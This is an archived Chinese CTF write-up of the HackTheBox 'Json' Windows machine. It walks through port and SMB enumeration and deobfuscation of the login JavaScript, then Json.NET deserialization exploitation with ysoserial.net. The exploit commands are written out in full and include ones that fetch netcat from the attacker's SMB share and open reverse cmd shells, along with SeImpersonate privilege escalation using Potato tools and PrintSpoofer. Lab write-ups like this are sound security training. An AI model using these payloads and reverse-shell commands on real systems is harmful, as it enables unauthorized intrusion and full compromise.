---
title: HTB Json 靶机
author: grrchmy
blog_name: 白梦泽
blog_url: https://grrchmy.cn/
source_url: https://grrchmy.cn/2026/09/12/htb-json-ba-ji
published_at: '2026-09-12'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: HTB json About JSON is a medium difficul…
license: 版权归原作者所有
content_hash: sha256:8adc8ab0b982390757ecfc66a31c17c6736d8c71cbb2074116ca6a318d2bce7d
---

> **原文标题**：HTB Json 靶机
> **作者 / 博客**：grrchmy（[白梦泽](https://grrchmy.cn/)）
> **原文链接**：<https://grrchmy.cn/2026/09/12/htb-json-ba-ji>
> **发布日期**：2026-09-12 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![](./images/01.webp)

2026年9月12日2026年9月12日[靶场渗透](https://grrchmy.cn/category/%e9%9d%b6%e5%9c%ba%e6%b8%97%e9%80%8f/)

# HTB json

#### About

JSON is a medium difficulty Windows machine running an IIS server with an ASP.NET application. The application is found to be vulnerable to .NET deserialization, which is exploited using ysoserial.net. A custom .NET program is found to be installed, which on reverse engineering reveals encrypted credentials for an administrator. These credentials can be decrypted and used to gain access to the FTP folder.

## 信息收集

```bash
sudo nmap --min-rate 10000 -p- 10.129.227.191

┌──(kali㉿kali)-[~/Desktop]
└─$ sudo nmap --min-rate 10000 -p-  10.129.227.191
[sudo] password for kali:
Starting Nmap 7.99 ( https://nmap.org ) at 2026-09-11 05:06 -0400
Nmap scan report for 10.129.227.191
Host is up (7.8s latency).
Not shown: 63237 filtered tcp ports (no-response), 2293 closed tcp ports (reset)
PORT    STATE SERVICE
21/tcp  open  ftp
80/tcp  open  http
135/tcp open  msrpc
139/tcp open  netbios-ssn
445/tcp open  microsoft-ds

Nmap done: 1 IP address (1 host up) scanned in 32.34 seconds

└─$ sudo nmap --min-rate 10000 10.129.227.191
Starting Nmap 7.99 ( https://nmap.org ) at 2026-09-11 05:07 -0400
Warning: 10.129.227.191 giving up on port because retransmission cap hit (10).
Nmap scan report for 10.129.227.191
Host is up (0.88s latency).
Not shown: 987 closed tcp ports (reset)
PORT      STATE SERVICE
21/tcp    open  ftp
80/tcp    open  http
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
445/tcp   open  microsoft-ds
5985/tcp  open  wsman
49152/tcp open  unknown
49153/tcp open  unknown
49154/tcp open  unknown
49155/tcp open  unknown
49156/tcp open  unknown
49157/tcp open  unknown
49158/tcp open  unknown
```

基于NetBIOS协议的SMB端口smb 139，ftp,微软数据库服务，windows远程管理服务，Rpc协议服务，80http.

详细信息扫描：

WARNING: Duplicate port number(s) specified. Are you alert enough to be using Nmap? Have some coffee or Jolt(tm).

```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ sudo nmap -sT -sV -sC -O -p21,80,135,139,445,5985,49152,49153,49154,49155,49156,49157,49157,49156 10.129.227.191
[sudo] password for kali:
Starting Nmap 7.99 ( https://nmap.org ) at 2026-09-11 05:16 -0400
WARNING: Duplicate port number(s) specified.  Are you alert enough to be using Nmap?  Have some coffee or Jolt(tm).
Nmap scan report for 10.129.227.191
Host is up (1.5s latency).

PORT      STATE SERVICE      VERSION
21/tcp    open  ftp          FileZilla ftpd 0.9.60 beta
| ftp-syst:
|_  SYST: UNIX emulated by FileZilla
80/tcp    open  http         Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
| http-methods:
|_  Potentially risky methods: TRACE
|_http-server-header: Microsoft-IIS/8.5
|_http-title: Json HTB
135/tcp   open  msrpc        Microsoft Windows RPC
139/tcp   open  netbios-ssn  Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds Microsoft Windows Server 2008 R2 - 2012 microsoft-ds
5985/tcp  open  http         Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
49152/tcp open  msrpc        Microsoft Windows RPC
49153/tcp open  msrpc        Microsoft Windows RPC
49154/tcp open  msrpc        Microsoft Windows RPC
49155/tcp open  msrpc        Microsoft Windows RPC
49156/tcp open  msrpc        Microsoft Windows RPC
49157/tcp open  msrpc        Microsoft Windows RPC
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Aggressive OS guesses: Microsoft Windows Server 2012 or 2012 R2 (98%), Microsoft Windows 7, Windows Server 2012, or Windows 8.1 Update 1 (96%), Microsoft Windows Server 2012 (96%), Microsoft Windows Vista SP2 or Windows 7 or Windows Server 2008 R2 or Windows 8.1 (96%), Microsoft Windows Vista SP1 (95%), Microsoft Windows Server 2012 R2 Update 1 (95%), Microsoft Windows Server 2012 R2 (94%), Microsoft Windows Server 2012 or Server 2012 R2 (94%), Microsoft Windows Server 2008 R2 SP1 (93%), Microsoft Windows Vista Business (93%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 2 hops
Service Info: OSs: Windows, Windows Server 2008 R2 - 2012; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode:
|   3.0.2:
|_    Message signing enabled but not required
|_nbstat: NetBIOS name: JSON, NetBIOS user: <unknown>, NetBIOS MAC: a2:de:ad:79:69:f1 (unknown)
| smb-security-mode:
|   account_used: guest
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: disabled (dangerous, but default)
| smb2-time:
|   date: 2026-09-11T09:18:01
|_  start_date: 2026-09-11T08:58:31
|_clock-skew: mean: -2s, deviation: 0s, median: -2s

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 103.75 seconds

┌──(kali㉿kali)-[~/Desktop]
└─$
```

有时差，有smb，有fpt,有rpc:

漏洞脚本扫描：

```bash
 sudo nmap --script=vuln -p21,80,135,139,445,5985 10.129.227.191
┌─[us-dedivip-3]─[10.10.15.22]─[zeeker001fr@htb-mat9uxspry-htb-cloud-com]─[~]
└──╼ [★]$ sudo nmap --script=vuln -p21,80,135,139,445,5985 10.129.227.191
Starting Nmap 7.95 ( https://nmap.org ) at 2026-09-11 08:18 EDT
Nmap scan report for 10.129.227.191
Host is up (0.25s latency).

PORT     STATE SERVICE
21/tcp   open  ftp
80/tcp   open  http
|_http-dombased-xss: Couldn't find any DOM based XSS.
| http-fileupload-exploiter:
|
|     Couldn't find a file-type field.
|
|     Couldn't find a file-type field.
|
|_    Couldn't find a file-type field.
|_http-stored-xss: Couldn't find any stored XSS vulnerabilities.
|_http-csrf: Couldn't find any CSRF vulnerabilities.
| http-enum:
|_  /login.html: Possible admin folder
135/tcp  open  msrpc
139/tcp  open  netbios-ssn
445/tcp  open  microsoft-ds
5985/tcp open  wsman

Host script results:
|_smb-vuln-ms10-054: false
|_samba-vuln-cve-2012-1182: No accounts left to try
|_smb-vuln-ms10-061: No accounts left to try

Nmap done: 1 IP address (1 host up) scanned in 720.90 seconds
```

![image-20260911172735377](./images/02.webp)

简直过了一个世纪，漏洞脚本扫描没有有效信息。

等着先去看看80端口：

![image-20260911173149025](./images/03.webp)

admin/admin:

![image-20260911173317486](./images/04.webp)

还没看smb，尝试空密码空用户：

nxc当中的smb模块和smbmap的结果

```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ nxc smb 10.129.227.191 -u '' -p '' --dir
SMB         10.129.227.191  445    JSON             [*] Windows Server 2012 R2 Datacenter 9600 x64 (name:JSON) (domain:json) (signing:False) (SMBv1:True)
SMB         10.129.227.191  445    JSON             [-] json\: STATUS_ACCESS_DENIED

┌─[us-dedivip-3]─[10.10.15.22]─[zeeker001fr@htb-mat9uxspry-htb-cloud-com]─[~]
└──╼ [★]$ smbmap -H json.htb

    ________  ___      ___  _______   ___      ___       __         _______
   /"       )|"  \    /"  ||   _  "\ |"  \    /"  |     /""\       |   __ "\
  (:   \___/  \   \  //   |(. |_)  :) \   \  //   |    /    \      (. |__) :)
   \___  \    /\  \/.    ||:     \/   /\   \/.    |   /' /\  \     |:  ____/
    __/  \   |: \.        |(|  _  \  |: \.        |  //  __'  \    (|  /
   /" \   :) |.  \    /:  ||: |_)  :)|.  \    /:  | /   /  \   \  /|__/ \
  (_______/  |___|\__/|___|(_______/ |___|\__/|___|(___/    \___)(_______)
-----------------------------------------------------------------------------
SMBMap - Samba Share Enumerator v1.10.7 | Shawn Evans - [email protected]
                     https://github.com/ShawnDEvans/smbmap

[*] Detected 1 hosts serving SMB
[*] Established 1 SMB connections(s) and 0 authenticated session(s)
[!] Something weird happened on (10.129.227.191) Error occurs while reading from remote(104) on line 1015
[*] Closed 1 connections
```

得知操作系统，不允许空用户空用户

ftp不支持匿名用户登录：

![image-20260911202151297](./images/05.webp)

尝试enum4linux

Preferred dialect: SMB 3.0

```bash
┌─[us-dedivip-3]─[10.10.15.22]─[zeeker001fr@htb-mat9uxspry-htb-cloud-com]─[~]
└──╼ [★]$ enum4linux-ng -A json.htb
ENUM4LINUX - next generation (v1.3.10)

 ==========================
|    Target Information    |
 ==========================
[*] Target ........... json.htb
[*] Username ......... ''
[*] Random Username .. 'ivpcjidt'
[*] Password ......... ''
[*] Timeout .......... 10 second(s)

 =================================
|    Listener Scan on json.htb    |
 =================================
[*] Checking LDAP
[-] Could not connect to LDAP on 389/tcp: connection refused
[*] Checking LDAPS
[-] Could not connect to LDAPS on 636/tcp: connection refused
[*] Checking SMB
[+] SMB is accessible on 445/tcp
[*] Checking SMB over NetBIOS
[+] SMB over NetBIOS is accessible on 139/tcp

 =======================================================
|    NetBIOS Names and Workgroup/Domain for json.htb    |
 =======================================================
[+] Got domain/workgroup name: WORKGROUP
[+] Full NetBIOS names information:
- WORKGROUP       <00> - <GROUP> B <ACTIVE>  Domain/Workgroup Name
- JSON            <00> -         B <ACTIVE>  Workstation Service
- JSON            <20> -         B <ACTIVE>  File Server Service
- MAC Address = A2-DE-AD-79-69-F1

 =====================================
|    SMB Dialect Check on json.htb    |
 =====================================
[*] Trying on 445/tcp
[+] Supported dialects and settings:
Supported dialects:
  SMB 1.0: true
  SMB 2.0.2: true
  SMB 2.1: true
  SMB 3.0: true
  SMB 3.1.1: false
Preferred dialect: SMB 3.0
SMB1 only: false
SMB signing required: false

 =======================================================
|    Domain Information via SMB session for json.htb    |
 =======================================================
[*] Enumerating via unauthenticated SMB session on 445/tcp
[+] Found domain information via SMB
NetBIOS computer name: JSON
NetBIOS domain name: ''
DNS domain: json
FQDN: json
Derived membership: workgroup member
Derived domain: unknown

 =====================================
|    RPC Session Check on json.htb    |
 =====================================
[*] Check for anonymous access (null session)
[-] Could not establish null session: STATUS_ACCESS_DENIED
[*] Check for guest access
[-] Could not establish guest session: STATUS_LOGON_FAILURE
[-] Sessions failed, neither null nor user sessions were possible

 ===========================================
|    OS Information via RPC for json.htb    |
 ===========================================
[*] Enumerating via unauthenticated SMB session on 445/tcp
[+] Found OS information via SMB
[*] Enumerating via 'srvinfo'
[-] Skipping 'srvinfo' run, not possible with provided credentials
[+] After merging OS information we have the following result:
OS: Windows Server 2012 R2 Datacenter 9600
OS version: '6.3'
OS release: ''
OS build: '9600'
Native OS: Windows Server 2012 R2 Datacenter 9600
Native LAN manager: Windows Server 2012 R2 Datacenter 6.3
Platform id: null
Server type: null
Server type string: null

[!] Aborting remainder of tests since sessions failed, rerun with valid credentials

Completed after 16.66 seconds
```

莫名报错。[!] 由于会话失败，已中止剩余测试，请使用有效凭据重新运行。

并没有进一步的信息。

80端口使用的主题是sbadmin:

![image-20260911215211969](./images/06.webp)

![image-20260911203714827](./images/07.webp)

[GitHub – StartBootstrap/startbootstrap-sb-admin: A free, open source, Bootstrap admin theme created by Start Bootstrap · GitHub](https://github.com/startbootstrap/startbootstrap-sb-admin)

![image-20260911211541033](./images/08.webp)

```js
 <script src="/js/app.min.js"></script>
```

这个是加了混淆的js：

```js
var _0xd18f = ["\x70\x72\x69\x6E\x63\x69\x70\x61\x6C\x43\x6F\x6E\x74\x72\x6F\x6C\x6C\x65\x72", "\x24\x68\x74\x74\x70", "\x24\x73\x63\x6F\x70\x65", "\x24\x63\x6F\x6F\x6B\x69\x65\x73", "\x4F\x41\x75\x74\x68\x32", "\x67\x65\x74", "\x55\x73\x65\x72\x4E\x61\x6D\x65", "\x4E\x61\x6D\x65", "\x64\x61\x74\x61", "\x72\x65\x6D\x6F\x76\x65", "\x68\x72\x65\x66", "\x6C\x6F\x63\x61\x74\x69\x6F\x6E", "\x6C\x6F\x67\x69\x6E\x2E\x68\x74\x6D\x6C", "\x74\x68\x65\x6E", "\x2F\x61\x70\x69\x2F\x41\x63\x63\x6F\x75\x6E\x74\x2F", "\x63\x6F\x6E\x74\x72\x6F\x6C\x6C\x65\x72", "\x6C\x6F\x67\x69\x6E\x43\x6F\x6E\x74\x72\x6F\x6C\x6C\x65\x72", "\x63\x72\x65\x64\x65\x6E\x74\x69\x61\x6C\x73", "", "\x65\x72\x72\x6F\x72", "\x69\x6E\x64\x65\x78\x2E\x68\x74\x6D\x6C", "\x6C\x6F\x67\x69\x6E", "\x6D\x65\x73\x73\x61\x67\x65", "\x49\x6E\x76\x61\x6C\x69\x64\x20\x43\x72\x65\x64\x65\x6E\x74\x69\x61\x6C\x73\x2E", "\x73\x68\x6F\x77", "\x6C\x6F\x67", "\x2F\x61\x70\x69\x2F\x74\x6F\x6B\x65\x6E", "\x70\x6F\x73\x74", "\x6A\x73\x6F\x6E", "\x6E\x67\x43\x6F\x6F\x6B\x69\x65\x73", "\x6D\x6F\x64\x75\x6C\x65"]; angular[_0xd18f[30]](_0xd18f[28], [_0xd18f[29]])[_0xd18f[15]](_0xd18f[16], [_0xd18f[1], _0xd18f[2], _0xd18f[3], function (_0x30f6x1, _0x30f6x2, _0x30f6x3) { _0x30f6x2[_0xd18f[17]] = { UserName: _0xd18f[18], Password: _0xd18f[18] }; _0x30f6x2[_0xd18f[19]] = { message: _0xd18f[18], show: false }; var _0x30f6x4 = _0x30f6x3[_0xd18f[5]](_0xd18f[4]); if (_0x30f6x4) { window[_0xd18f[11]][_0xd18f[10]] = _0xd18f[20] }; _0x30f6x2[_0xd18f[21]] = function () { _0x30f6x1[_0xd18f[27]](_0xd18f[26], _0x30f6x2[_0xd18f[17]])[_0xd18f[13]](function (_0x30f6x5) { window[_0xd18f[11]][_0xd18f[10]] = _0xd18f[20] }, function (_0x30f6x6) { _0x30f6x2[_0xd18f[19]][_0xd18f[22]] = _0xd18f[23]; _0x30f6x2[_0xd18f[19]][_0xd18f[24]] = true; console[_0xd18f[25]](_0x30f6x6) }) } }])[_0xd18f[15]](_0xd18f[0], [_0xd18f[1], _0xd18f[2], _0xd18f[3], function (_0x30f6x1, _0x30f6x2, _0x30f6x3) { var _0x30f6x4 = _0x30f6x3[_0xd18f[5]](_0xd18f[4]); if (_0x30f6x4) { _0x30f6x1[_0xd18f[5]](_0xd18f[14], { headers: { "\x42\x65\x61\x72\x65\x72": _0x30f6x4 } })[_0xd18f[13]](function (_0x30f6x5) { _0x30f6x2[_0xd18f[6]] = _0x30f6x5[_0xd18f[8]][_0xd18f[7]] }, function (_0x30f6x6) { _0x30f6x3[_0xd18f[9]](_0xd18f[4]); window[_0xd18f[11]][_0xd18f[10]] = _0xd18f[12] }) } else { window[_0xd18f[11]][_0xd18f[10]] = _0xd18f[12] } }])
```

用[Online JavaScript beautifier](https://beautifier.io/)来简单去除混淆：

```bash
var _0xd18f = ["\x70\x72\x69\x6E\x63\x69\x70\x61\x6C\x43\x6F\x6E\x74\x72\x6F\x6C\x6C\x65\x72", "\x24\x68\x74\x74\x70", "\x24\x73\x63\x6F\x70\x65", "\x24\x63\x6F\x6F\x6B\x69\x65\x73", "\x4F\x41\x75\x74\x68\x32", "\x67\x65\x74", "\x55\x73\x65\x72\x4E\x61\x6D\x65", "\x4E\x61\x6D\x65", "\x64\x61\x74\x61", "\x72\x65\x6D\x6F\x76\x65", "\x68\x72\x65\x66", "\x6C\x6F\x63\x61\x74\x69\x6F\x6E", "\x6C\x6F\x67\x69\x6E\x2E\x68\x74\x6D\x6C", "\x74\x68\x65\x6E", "\x2F\x61\x70\x69\x2F\x41\x63\x63\x6F\x75\x6E\x74\x2F", "\x63\x6F\x6E\x74\x72\x6F\x6C\x6C\x65\x72", "\x6C\x6F\x67\x69\x6E\x43\x6F\x6E\x74\x72\x6F\x6C\x6C\x65\x72", "\x63\x72\x65\x64\x65\x6E\x74\x69\x61\x6C\x73", "", "\x65\x72\x72\x6F\x72", "\x69\x6E\x64\x65\x78\x2E\x68\x74\x6D\x6C", "\x6C\x6F\x67\x69\x6E", "\x6D\x65\x73\x73\x61\x67\x65", "\x49\x6E\x76\x61\x6C\x69\x64\x20\x43\x72\x65\x64\x65\x6E\x74\x69\x61\x6C\x73\x2E", "\x73\x68\x6F\x77", "\x6C\x6F\x67", "\x2F\x61\x70\x69\x2F\x74\x6F\x6B\x65\x6E", "\x70\x6F\x73\x74", "\x6A\x73\x6F\x6E", "\x6E\x67\x43\x6F\x6F\x6B\x69\x65\x73", "\x6D\x6F\x64\x75\x6C\x65"];
angular[_0xd18f[30]](_0xd18f[28], [_0xd18f[29]])[_0xd18f[15]](_0xd18f[16], [_0xd18f[1], _0xd18f[2], _0xd18f[3], function(_0x30f6x1, _0x30f6x2, _0x30f6x3) {
    _0x30f6x2[_0xd18f[17]] = {
        UserName: _0xd18f[18],
        Password: _0xd18f[18]
    };
    _0x30f6x2[_0xd18f[19]] = {
        message: _0xd18f[18],
        show: false
    };
    var _0x30f6x4 = _0x30f6x3[_0xd18f[5]](_0xd18f[4]);
    if (_0x30f6x4) {
        window[_0xd18f[11]][_0xd18f[10]] = _0xd18f[20]
    };
    _0x30f6x2[_0xd18f[21]] = function() {
        _0x30f6x1[_0xd18f[27]](_0xd18f[26], _0x30f6x2[_0xd18f[17]])[_0xd18f[13]](function(_0x30f6x5) {
            window[_0xd18f[11]][_0xd18f[10]] = _0xd18f[20]
        }, function(_0x30f6x6) {
            _0x30f6x2[_0xd18f[19]][_0xd18f[22]] = _0xd18f[23];
            _0x30f6x2[_0xd18f[19]][_0xd18f[24]] = true;
            console[_0xd18f[25]](_0x30f6x6)
        })
    }
}])[_0xd18f[15]](_0xd18f[0], [_0xd18f[1], _0xd18f[2], _0xd18f[3], function(_0x30f6x1, _0x30f6x2, _0x30f6x3) {
    var _0x30f6x4 = _0x30f6x3[_0xd18f[5]](_0xd18f[4]);
    if (_0x30f6x4) {
        _0x30f6x1[_0xd18f[5]](_0xd18f[14], {
            headers: {
                "\x42\x65\x61\x72\x65\x72": _0x30f6x4
            }
        })[_0xd18f[13]](function(_0x30f6x5) {
            _0x30f6x2[_0xd18f[6]] = _0x30f6x5[_0xd18f[8]][_0xd18f[7]]
        }, function(_0x30f6x6) {
            _0x30f6x3[_0xd18f[9]](_0xd18f[4]);
            window[_0xd18f[11]][_0xd18f[10]] = _0xd18f[12]
        })
    } else {
        window[_0xd18f[11]][_0xd18f[10]] = _0xd18f[12]
    }
}])
```

存在16进制字符，动用魔法解除混淆：

```js
var _0xd18f = [
  "principalController",
  "$http",
  "$scope",
  "$cookies",
  "OAuth2",
  "get",
  "UserName",
  "Name",
  "data",
  "remove",
  "href",
  "location",
  "login.html",
  "then",
  "/api/Account/",
  "controller",
  "loginController",
  "credentials",
  "",
  "error",
  "index.html",
  "login",
  "message",
  "Invalid Credentials.",
  "show",
  "log",
  "/api/token",
  "post",
  "json",
  "ngCookies",
  "module"
];
angular.module("json", ["ngCookies"]).controller("loginController", ["$http", "$scope", "$cookies", function($http, $scope, $cookies) {
    $scope.credentials = {
        UserName: "",
        Password: ""
    };

    $scope.error = {
        message: "",
        show: false
    };

    var token = $cookies.get("OAuth2");

    if (token) {
        window.location.href = "index.html";
    }

    $scope.login = function() {
        $http.post("/api/token", $scope.credentials).then(function(response) {
            window.location.href = "index.html";
        }, function(error) {
            $scope.error.message = "Invalid Credentials.";
            $scope.error.show = true;
            console.log(error);
        });
    };
}]).controller("principalController", ["$http", "$scope", "$cookies", function($http, $scope, $cookies) {
    var token = $cookies.get("OAuth2");

    if (token) {
        $http.get("/api/Account/", {
            headers: {
                "Bearer": token
            }
        }).then(function(response) {
            $scope.UserName = response.data.Name;
        }, function(error) {
            $cookies.remove("OAuth2");
            window.location.href = "login.html";
        });
    } else {
        window.location.href = "login.html";
    }
}]);
```

这段js是一个登录页检验Oauth登录token的逻辑，初始化用户名，密码。loginController检查OAuth2 Cookie，存在则跳转后台，否则登录页（login.html）,用户提交登录，会向/api/Account验证用户名密码。

让我们抓包来看看：

![image-20260911215432153](./images/09.webp)

正常登录的时候Bearer字段使用base64加密内容，随便修改这个字段的内容，然后bse64加密发包，查看相应：

![image-20260911215818705](./images/10.webp)

Cannot deserialize Json.Net Object

“未能反序列化 Json.Net 对象”

意味着这里可能存在Js反序列化，为此验证，可以使用js反序列化生成工具：

Deserialization payload generator for a variety of .NET formatters

```bash
https://github.com/pwntester/ysoserial.net
```

下载下来，在windows上写简单的执行命令：

`bash
./ysoserial.exe -c "ping -n 10 10.10.15.22" -o base64 -g ObjectDataProvider -f Json.net`

https://github.com/pwntester/ysoserial.net/releases/download/v1.36/ysoserial-1dba9c4416ba6e79b6b262b758fa75e2ee9008e9.zip

用tshark抓取流量：

```bash
sudo tshark -i tun0 >log.txt
```

![image-20260912112630678](./images/11.webp)

只看靶机的流量：

```bash
cat log.txt | grep 10.129.227.191
```

![image-20260912112952375](./images/12.webp)

靶机执行了ping 操作证明的确存在反序化漏洞利用。

反弹shell操作，靶机上没有nc，使用smb服务传输文件：

[netcat 1.11 for Win32/Win64](https://eternallybored.org/misc/netcat/)

```bash
┌─[us-dedivip-3]─[10.10.15.22]─[zeeker001fr@htb-b1rrepswqt-htb-cloud-com]─[~]
└──╼ [★]$ file nc64.exe
nc64.exe: PE32+ executable for MS Windows 5.02 (console), x86-64 (stripped to external PDB), 7 sections
```

开启smb，让靶机能远程调用ncx64.exe:

```bash
sudo impacket-smbserver qingshu . -smb2support
```

生成反序列化payload:

```bash
./ysoserial.exe -c "START /B \\10.10.15.22\qingshu\nc64.exe 10.10.15.22 9001 -e cmd" -o base64 -g ObjectDataProvider -f Json.net
```

![image-20260912152329222](./images/13.webp)

在攻击机上监听：

```bash
sudo rlwrap -cAr nc -lvnp 9001
```

`lwrap` 套在 `nc` 外面后，可以给 `nc` 提供类似 bash 的行编辑能力

`-c`：启用文件名补全，按 Tab 可以补全文件名。

`-A`：ANSI 颜色感知，能正确处理带颜色控制符的输出，避免提示符错乱。

`-r`：记住历史，支持上下箭头翻阅之前输入过的命令

执行反序列化：

![image-20260912153011994](./images/14.webp)

![image-20260912153005389](./images/15.webp)

![image-20260912152958751](./images/16.webp)

```bash
┌─[us-dedivip-3]─[10.10.15.22]─[zeeker001fr@htb-b1rrepswqt-htb-cloud-com]─[~]
└──╼ [★]$ sudo rlwrap -cAr nc -lvnp 9001
Listening on 0.0.0.0 9001
Connection received on 10.129.227.191 54559
Microsoft Windows [Version 6.3.9600]
(c) 2013 Microsoft Corporation. All rights reserved.

c:\windows\system32\inetsrv>whoami
whoami
json\userpool

c:\windows\system32\inetsrv>ipconfig
ipconfig

Windows IP Configuration

Ethernet adapter Ethernet0 2:

   Connection-specific DNS Suffix  . : .htb
   IPv6 Address. . . . . . . . . . . : dead:beef::81bf:3cd5:e7c0:3dca
   Link-local IPv6 Address . . . . . : fe80::81bf:3cd5:e7c0:3dca%15
   IPv4 Address. . . . . . . . . . . : 10.129.227.191
   Subnet Mask . . . . . . . . . . . : 255.255.0.0
   Default Gateway . . . . . . . . . : 10.129.0.1

Tunnel adapter isatap..htb:

   Media State . . . . . . . . . . . : Media disconnected
   Connection-specific DNS Suffix  . : .htb

c:\windows\system32\inetsrv>
```

查看操作系统信息：

```bash
c:\windows\system32\inetsrv>systeminfo
systeminfo

Host Name:                 JSON
OS Name:                   Microsoft Windows Server 2012 R2 Datacenter
OS Version:                6.3.9600 N/A Build 9600
OS Manufacturer:           Microsoft Corporation
OS Configuration:          Standalone Server
OS Build Type:             Multiprocessor Free
Registered Owner:          Windows User
Registered Organization:
Product ID:                00252-80005-00001-AA602
Original Install Date:     5/22/2019, 4:27:16 PM
System Boot Time:          9/11/2026, 4:58:17 AM
System Manufacturer:       VMware, Inc.
System Model:              VMware Virtual Platform
System Type:               x64-based PC
Processor(s):              2 Processor(s) Installed.
                           [01]: AMD64 Family 25 Model 1 Stepping 1 AuthenticAMD ~2445 Mhz
                           [02]: AMD64 Family 25 Model 1 Stepping 1 AuthenticAMD ~2445 Mhz
BIOS Version:              Phoenix Technologies LTD 6.00, 11/12/2020
Windows Directory:         C:\Windows
System Directory:          C:\Windows\system32
Boot Device:               \Device\HarddiskVolume1
System Locale:             en-us;English (United States)
Input Locale:              es-mx;Spanish (Mexico)
Time Zone:                 (UTC-05:00) Eastern Time (US & Canada)
Total Physical Memory:     8,191 MB
Available Physical Memory: 7,525 MB
Virtual Memory: Max Size:  9,471 MB
Virtual Memory: Available: 8,791 MB
Virtual Memory: In Use:    680 MB
Page File Location(s):     C:\pagefile.sys
Domain:                    WORKGROUP
Logon Server:              N/A
Hotfix(s):                 N/A
Network Card(s):           1 NIC(s) Installed.
                           [01]: vmxnet3 Ethernet Adapter
                                 Connection Name: Ethernet0 2
                                 DHCP Enabled:    Yes
                                 DHCP Server:     10.10.10.2
                                 IP address(es)
                                 [01]: 10.129.227.191
                                 [02]: fe80::81bf:3cd5:e7c0:3dca
                                 [03]: dead:beef::81bf:3cd5:e7c0:3dca
Hyper-V Requirements:      A hypervisor has been detected. Features required for Hyper-V will not be displayed.
```

使用dir命令递归查询flag：

```bash
c:\windows\system32\inetsrv>dir c:\users\*.txt /s
dir c:\users\*.txt /s
 Volume in drive C has no label.
 Volume Serial Number is AEF2-0DF2

 Directory of c:\users\All Users\VMware\VMware CAF\pme\data\input\persistence\protocol\amqpBroker_default

05/22/2019  04:28 PM                79 uri_amqp.txt
05/22/2019  04:28 PM                63 uri_tunnel.txt
               2 File(s)            142 bytes

 Directory of c:\users\All Users\VMware\VMware Tools

05/22/2019  04:28 PM             4,344 manifest.txt
               1 File(s)          4,344 bytes

 Directory of c:\users\All Users\VMware\VMware Tools\Unity Filters

02/20/2019  04:11 AM             1,433 adobeflashcs3.txt
02/20/2019  04:11 AM             1,712 adobephotoshopcs3.txt
02/20/2019  04:11 AM               588 googledesktop.txt
02/20/2019  04:11 AM             1,265 microsoftoffice.txt
02/20/2019  04:11 AM               907 vistasidebar.txt
02/20/2019  04:11 AM               152 visualstudio2005.txt
02/20/2019  04:11 AM             3,739 vmwarefilters.txt
02/20/2019  04:11 AM               399 win7gadgets.txt
               8 File(s)         10,195 bytes

 Directory of c:\users\userpool\AppData\Local\Microsoft\Internet Explorer

05/22/2019  05:07 PM             6,501 brndlog.txt
               1 File(s)          6,501 bytes

 Directory of c:\users\userpool\AppData\Local\Microsoft\Windows\INetCookies

03/17/2021  11:00 AM               109 HZTIQM7I.txt
03/17/2021  11:00 AM               561 RRKE191U.txt
               2 File(s)            670 bytes

 Directory of c:\users\userpool\Desktop

09/11/2026  04:59 AM                34 user.txt
               1 File(s)             34 bytes

     Total Files Listed:
              15 File(s)         21,886 bytes
               0 Dir(s)   4,616,372,224 bytes free

c:\windows\system32\inetsrv>
```

## 提权

当前是cmd的shell，查看当前用户的权限：

```bash
whoami /priv

c:\windows\system32\inetsrv>whoami /priv
whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                               State
============================= ========================================= ========
SeAssignPrimaryTokenPrivilege Replace a process level token             Disabled
SeIncreaseQuotaPrivilege      Adjust memory quotas for a process        Disabled
SeAuditPrivilege              Generate security audits                  Disabled
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled
SeImpersonatePrivilege        Impersonate a client after authentication Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set            Disabled
```

SeImpersonatePrivilege Impersonate a client after authentication 权限允许，尝试搜：

![image-20260912160038417](./images/17.webp)

除了PrintSpoofer还可以本地土豆系列提权。尝试土豆提权：

[tylerdotrar/SigmaPotato: SeImpersonate privilege escalation tool for Windows 8 – 11 and Windows Server 2012 – 2022 with extensive PowerShell and .NET reflection support.](https://github.com/tylerdotrar/SigmaPotato)

```bash
copy \\10.10.15.22\qingshu\SigmaPotato.exe .\SigmaPotato.exe
```

![image-20260912160737673](./images/18.webp)

```bash
c:\ProgramData>dir
dir
 Volume in drive C has no label.
 Volume Serial Number is AEF2-0DF2

 Directory of c:\ProgramData

05/22/2019  04:27 PM    <DIR>          Package Cache
11/21/2014  03:24 AM    <DIR>          regid.1991-06.com.microsoft
09/12/2026  04:03 AM            63,488 SigmaPotato.exe
05/22/2019  04:28 PM    <DIR>          VMware
               1 File(s)         63,488 bytes
               3 Dir(s)   4,616,257,536 bytes free
```

**Requirements: 要求：**

```
Run as a user with 'SeImpersonatePrivilege' (or 'SeAssignPrimaryTokenPrivilege') user rights.
```

![image-20260912161727923](./images/19.webp)

提示管道建立失败，换GodPotato尝试：

[BeichenDream/GodPotato](https://github.com/BeichenDream/GodPotato)

Affected version:

Windows Server 2012 – Windows Server 2022 Windows8 – Windows 11

符合靶机版本

![image-20260912162117773](./images/20.webp)

在该页查看了例子，创建管道，但这台靶机上**[SigmaPotato](https://github.com/tylerdotrar/SigmaPotato)**报错点在于创建管道失败。

PrintSpoofer： [itm4n/PrintSpoofer: Abusing impersonation privileges through the “Printer Bug”](https://github.com/itm4n/PrintSpoofer)

![image-20260912162750395](./images/21.webp)

靶机的powershell交互不正常：

![image-20260912162917748](./images/22.webp)

```bash
PrintSpoofer64.exe -c "\\10.10.15.22\qingshu\nc64.exe 10.10.15.22 9002 -e cmd"
```

![image-20260912163639208](./images/23.webp)

